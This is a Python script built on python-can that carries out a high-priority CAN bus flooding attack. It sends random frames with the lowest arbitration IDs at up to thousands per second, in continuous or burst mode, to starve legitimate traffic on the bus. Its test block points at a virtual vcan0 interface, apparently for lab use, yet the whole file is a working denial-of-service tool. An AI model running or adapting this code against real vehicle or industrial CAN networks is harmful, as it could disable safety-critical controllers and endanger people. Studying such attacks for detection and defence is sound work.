import can
import time
import threading
import logging
from dataclasses import dataclass
from typing import Optional
import random

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s'
)
logger = logging.getLogger(__name__)

@dataclass
class AttackConfiguration:
    """Configuration for flooding attack"""
    attack_id_min: int = 0x001  # Highest priority range
    attack_id_max: int = 0x010  # Highest priority range
    message_rate: float = 5000.0  # Messages per second
    data_length: int = 8  # Bytes
    duration: float = 60.0  # Seconds
    burst_mode: bool = False
    burst_duration: float = 0.2  # Seconds
    burst_interval: float = 1.0  # Seconds

class HighPriorityFloodingAttack:
    """High-priority message flooding attack implementation"""
    
    def __init__(self, bus: can.Bus, config: AttackConfiguration):
        self.bus = bus
        self.config = config
        self.running = False
        self.attack_thread = None
        self.messages_sent = 0
        self.start_time = 0
        self.stop_time = 0
        
    def _generate_attack_message(self) -> can.Message:
        """Generate single attack message"""
        # Random ID within attack range (all high priority)
        attack_id = random.randint(self.config.attack_id_min, self.config.attack_id_max)
        
        # Random data payload
        data = [random.randint(0, 255) for _ in range(self.config.data_length)]
        
        msg = can.Message(
            arbitration_id=attack_id,
            data=data,
            is_extended_id=False
        )
        
        return msg
    
    def _continuous_flood(self):
        """Continuous flooding mode"""
        inter_message_delay = 1.0 / self.config.message_rate
        
        logger.info(f"Starting continuous flood: {self.config.message_rate:.1f} msg/s")
        logger.info(f"Attack ID range: 0x{self.config.attack_id_min:03X} - 0x{self.config.attack_id_max:03X}")
        
        while self.running and (time.time() - self.start_time) < self.config.duration:
            try:
                msg = self._generate_attack_message()
                self.bus.send(msg)
                self.messages_sent += 1
                
                # Log progress every 1000 messages
                if self.messages_sent % 1000 == 0:
                    elapsed = time.time() - self.start_time
                    actual_rate = self.messages_sent / elapsed
                    logger.info(f"Sent {self.messages_sent} messages, "
                              f"actual rate: {actual_rate:.1f} msg/s")
                
                time.sleep(inter_message_delay)
                
            except can.CanError as e:
                logger.error(f"CAN error during attack: {e}")
                time.sleep(0.001)
    
    def _burst_flood(self):
        """Burst flooding mode"""
        messages_per_burst = int(self.config.message_rate * self.config.burst_duration)
        burst_inter_message_delay = self.config.burst_duration / messages_per_burst
        
        logger.info(f"Starting burst flood mode")
        logger.info(f"Burst: {messages_per_burst} messages in {self.config.burst_duration}s")
        logger.info(f"Interval: {self.config.burst_interval}s between bursts")
        
        burst_count = 0
        
        while self.running and (time.time() - self.start_time) < self.config.duration:
            # Burst phase
            logger.info(f"Burst #{burst_count + 1} starting...")
            burst_start = time.time()
            burst_messages = 0
            
            while (time.time() - burst_start) < self.config.burst_duration:
                try:
                    msg = self._generate_attack_message()
                    self.bus.send(msg)
                    self.messages_sent += 1
                    burst_messages += 1
                    time.sleep(burst_inter_message_delay)
                except can.CanError as e:
                    logger.error(f"CAN error during burst: {e}")
            
            logger.info(f"Burst #{burst_count + 1} complete: {burst_messages} messages")
            burst_count += 1
            
            # Quiet phase
            time.sleep(self.config.burst_interval)
    
    def start(self):
        """Start the attack"""
        if not self.running:
            self.running = True
            self.messages_sent = 0
            self.start_time = time.time()
            
            if self.config.burst_mode:
                self.attack_thread = threading.Thread(target=self._burst_flood, daemon=True)
            else:
                self.attack_thread = threading.Thread(target=self._continuous_flood, daemon=True)
            
            self.attack_thread.start()
            logger.info(f"Attack started at {self.start_time}")
    
    def stop(self):
        """Stop the attack"""
        if self.running:
            self.running = False
            self.stop_time = time.time()
            
            if self.attack_thread:
                self.attack_thread.join(timeout=2.0)
            
            duration = self.stop_time - self.start_time
            avg_rate = self.messages_sent / duration if duration > 0 else 0
            
            logger.info(f"Attack stopped after {duration:.2f} seconds")
            logger.info(f"Total messages sent: {self.messages_sent}")
            logger.info(f"Average rate: {avg_rate:.1f} msg/s")
    
    def get_statistics(self) -> dict:
        """Get attack statistics"""
        if self.start_time == 0:
            return {}
        
        end_time = self.stop_time if self.stop_time > 0 else time.time()
        duration = end_time - self.start_time
        
        return {
            'messages_sent': self.messages_sent,
            'duration_seconds': duration,
            'average_rate': self.messages_sent / duration if duration > 0 else 0,
            'target_rate': self.config.message_rate,
            'attack_id_range': (self.config.attack_id_min, self.config.attack_id_max)
        }

# Test execution
if __name__ == "__main__":
    # Initialize bus
    bus = can.interface.Bus(channel='vcan0', bustype='socketcan')
    
    # Configure attack
    config = AttackConfiguration(
        attack_id_min=0x001,
        attack_id_max=0x010,
        message_rate=3000.0,  # 3000 msg/s should saturate 500kbps bus
        data_length=8,
        duration=30.0,
        burst_mode=False
    )
    
    # Create and start attack
    attack = HighPriorityFloodingAttack(bus, config)
    
    try:
        attack.start()
        
        # Let attack run for configured duration
        time.sleep(config.duration + 1)
        
    except KeyboardInterrupt:
        logger.info("Attack interrupted by user")
    finally:
        attack.stop()
        stats = attack.get_statistics()
        
        logger.info("\n" + "=" * 80)
        logger.info("ATTACK STATISTICS")
        logger.info("=" * 80)
        for key, value in stats.items():
            logger.info(f"{key}: {value}")
        
        bus.shutdown()